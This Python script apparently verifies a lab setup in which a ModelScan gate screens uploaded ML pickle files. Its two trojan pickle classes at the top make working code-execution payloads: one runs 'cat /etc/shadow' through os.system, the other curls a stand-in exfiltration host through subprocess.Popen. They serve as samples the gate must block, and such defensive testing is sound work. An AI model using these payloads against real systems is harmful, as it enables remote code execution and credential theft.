#!/usr/bin/env python3
"""End-to-end 6-check verification of ProtectAI ModelScan v0.8.8 Air-Gapped ML Artifact Gate."""
import base64, json, os, pickle, re, subprocess, time, urllib.request
from pathlib import Path

GNS3 = os.environ.get("GNS3_SERVER", "http://127.0.0.1:3080").rstrip("/")
PROJECT_NAME = "ag-demo-modelscan-ml-artifact-supply-chain-gate"
ROOT = Path(__file__).resolve().parent.parent
CAP = ROOT / "captures"

class TrojanOsSystem:
    def __reduce__(self):
        return (os.system, ("id && cat /etc/shadow",))

class TrojanSubprocess:
    def __reduce__(self):
        return (subprocess.Popen, (["sh", "-c", "curl http://198.51.100.99/exfil"],))

SAFE_PKL_B64 = base64.b64encode(pickle.dumps({"model": "bgp-anomaly-v1", "weights": [0.12, -0.45, 0.88], "bias": 0.01})).decode()
TROJAN_SYS_B64 = base64.b64encode(pickle.dumps(TrojanOsSystem())).decode()
TROJAN_POPEN_B64 = base64.b64encode(pickle.dumps(TrojanSubprocess())).decode()

def api(method, path):
    with urllib.request.urlopen(urllib.request.Request(f"{GNS3}/v2{path}", method=method), timeout=60) as r:
        return json.loads(r.read())

def dexec(cid, cmd, check=True):
    return subprocess.run(["docker", "exec", cid, "sh", "-c", cmd], check=check, capture_output=True, text=True)

def upload_model(cid, url, name, b64_payload):
    py = (
        "import json, urllib.request, urllib.error\n"
        f"req = urllib.request.Request({url!r}, data=json.dumps({{'name': {name!r}, 'artifact_b64': {b64_payload!r}}}).encode(), headers={{'Content-Type': 'application/json'}})\n"
        "try:\n"
        "    r = urllib.request.urlopen(req, timeout=25)\n"
        "    print(r.status)\n"
        "    print(r.read().decode())\n"
        "except urllib.error.HTTPError as e:\n"
        "    print(e.code)\n"
        "    print(e.read().decode())\n"
    )
    out = subprocess.run(["docker", "exec", cid, "python3", "-c", py], check=True, capture_output=True, text=True).stdout.strip().splitlines()
    return int(out[0]), json.loads("\n".join(out[1:]))

def main():
    CAP.mkdir(parents=True, exist_ok=True)
    proj = next(p for p in api("GET", "/projects") if p["name"] == PROJECT_NAME)
    nodes = {n["name"]: n["properties"]["container_id"] for n in api("GET", f"/projects/{proj['project_id']}/nodes") if "container_id" in n.get("properties", {})}

    results = []
    def record(name, ok, detail):
        results.append((name, ok, detail))
        print(f"[{'PASS' if ok else 'FAIL'}] {name}: {detail}")

    dexec(nodes["Prod-ML-Registry"], "killall tcpdump 2>/dev/null || true; rm -f /tmp/modelscan-gate.pcap; nohup tcpdump -U -i eth0 -s 0 -nn -w /tmp/modelscan-gate.pcap 'tcp port 8080' >/tmp/tcpdump.log 2>&1 &", check=False)
    time.sleep(1.5)

    bypass = dexec(nodes["ML-DataScientist"], "curl -sS --max-time 2 -X POST http://198.51.100.20:8080/v1/register -d '{\"name\":\"bypass.pkl\"}'", check=False)
    fw_out = dexec(nodes["Edge-FRR-FW"], "$(command -v iptables-nft || command -v iptables) -L FORWARD -v -n").stdout
    drop_pkts = sum(int(m.group(1)) for m in re.finditer(r"^\s*(\d+)\s+\d+\s+DROP\s+.*198\.51\.100\.0/24", fw_out, re.M))
    ok1 = (bypass.returncode != 0 and drop_pkts >= 2)
    record("T1_FW_BLOCKS_DIRECT_ML_REGISTRY_BYPASS", ok1, f"bypass_rc={bypass.returncode}, fw_drop_pkts={drop_pkts}")

    c2, b2 = upload_model(nodes["ML-DataScientist"], "http://172.16.106.10:8080/v1/upload", "clean-weights.pkl", SAFE_PKL_B64)
    ok2 = (c2 == 200 and b2["decision"] == "APPROVED")
    record("T2_CLEAN_ML_WEIGHTS_APPROVED_200", ok2, f"http={c2}, decision={b2['decision']}, name={b2.get('name')}")

    c3, b3 = upload_model(nodes["ML-DataScientist"], "http://172.16.106.10:8080/v1/upload", "trojan-os-system.pkl", TROJAN_SYS_B64)
    (CAP / "modelscan-blocked-os-system.json").write_text(json.dumps(b3, indent=2) + "\n")
    ok3 = (c3 == 403 and b3.get("reason") == "MODELSCAN_UNSAFE_OPERATOR" and any("system" in o for o in b3.get("operators", [])))
    record("T3_MODELSCAN_BLOCKS_OS_SYSTEM_PICKLE_RCE_403", ok3, f"http={c3}, operators={b3.get('operators')}")

    c4, b4 = upload_model(nodes["ML-DataScientist"], "http://172.16.106.10:8080/v1/upload", "trojan-popen.pkl", TROJAN_POPEN_B64)
    (CAP / "modelscan-blocked-popen.json").write_text(json.dumps(b4, indent=2) + "\n")
    ok4 = (c4 == 403 and b4.get("reason") == "MODELSCAN_UNSAFE_OPERATOR" and any("Popen" in o for o in b4.get("operators", [])))
    record("T4_MODELSCAN_BLOCKS_SUBPROCESS_POPEN_RCE_403", ok4, f"http={c4}, operators={b4.get('operators')}")

    stats = json.loads(dexec(nodes["ModelScan-Gate"], "curl -sS http://127.0.0.1:8080/v1/stats").stdout)
    models = json.loads(dexec(nodes["Prod-ML-Registry"], "curl -sS http://127.0.0.1:8080/v1/models").stdout)
    trojan_hits = sum(1 for m in models["models"] if "trojan" in (m.get("name") or ""))
    ok5 = (stats["approved"] == 1 and stats["blocked"] == 2 and stats["unsafe_ops_total"] >= 2 and models["count"] == 1 and trojan_hits == 0)
    record("T5_STATS_AND_ML_REGISTRY_ZERO_TROJAN_MODELS", ok5, f"stats={stats}, registered_count={models['count']}, trojan_hits={trojan_hits}")

    time.sleep(1.0)
    dexec(nodes["Prod-ML-Registry"], "killall -INT tcpdump 2>/dev/null || true", check=False)
    time.sleep(1.0)
    pcap_dst = CAP / "modelscan-gate.pcap"
    subprocess.run(["docker", "cp", f"{nodes['Prod-ML-Registry']}:/tmp/modelscan-gate.pcap", str(pcap_dst)], check=True)
    raw_bytes = pcap_dst.read_bytes()
    wire_trojan = (b"trojan-" in raw_bytes or TROJAN_SYS_B64[:20].encode() in raw_bytes or TROJAN_POPEN_B64[:20].encode() in raw_bytes)
    td = dexec(nodes["Prod-ML-Registry"], "tcpdump -nn -r /tmp/modelscan-gate.pcap 2>/dev/null").stdout
    gate_pkts = sum(1 for l in td.splitlines() if "172.16.106.10" in l)
    dev_pkts = sum(1 for l in td.splitlines() if "10.106.10.10" in l)
    ok6 = (len(raw_bytes) > 400 and gate_pkts >= 6 and dev_pkts == 0 and not wire_trojan)
    record("T6_WIRE_PCAP_CLEAN_MODELS_ONLY", ok6, f"pcap_bytes={len(raw_bytes)}, gate_pkts={gate_pkts}, dev_wire_pkts={dev_pkts}, wire_trojan={wire_trojan}")

    passed = sum(1 for _, ok, _ in results if ok)
    summary = f"SUMMARY: {passed}/{len(results)} PASS"
    print(summary)
    (CAP / "verify-output.txt").write_text("\n".join(f"[{'PASS' if ok else 'FAIL'}] {n}: {d}" for n, ok, d in results) + f"\n{summary}\n")
    raise SystemExit(0 if passed == len(results) else 1)

if __name__ == "__main__":
    main()
